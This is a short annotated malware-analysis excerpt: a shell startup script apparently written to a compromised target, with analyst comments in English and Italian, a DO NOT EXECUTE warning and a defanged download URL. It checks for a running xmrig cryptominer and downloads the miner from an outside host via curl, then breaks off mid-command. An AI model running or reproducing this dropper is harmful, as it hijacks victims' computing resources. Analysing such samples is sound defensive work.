#!/bin/sh
# Startup script written to the target via base64. Reformatted and commented.
# <SENSOR> = identifier derived from the target IP (redacted). TRUNCATED in the log. DO NOT EXECUTE.
B=/tmp/xmrig_pg<SENSOR>      # binario del miner
C=/tmp/.xc_pg<SENSOR>        # nome nascosto (dal prefisso "c": probabile config, non confermato)
O=/tmp/.xo_pg<SENSOR>        # nome nascosto (dal prefisso "o": probabile output, non confermato)

# if the miner is already running it does nothing: the crontab calls it every minute
[ -x $B ] && pgrep -f "$B" >/dev/null 2>&1 && exit 0

# downloads the disguised file; an alternative after || follows (not recovered)
( curl -fsSL -m 120 hxxp://k.vietnam852[.]com:88/look/xmrig.x -o $B.x 2>/dev/null || curl -fsS
# ... [troncato]
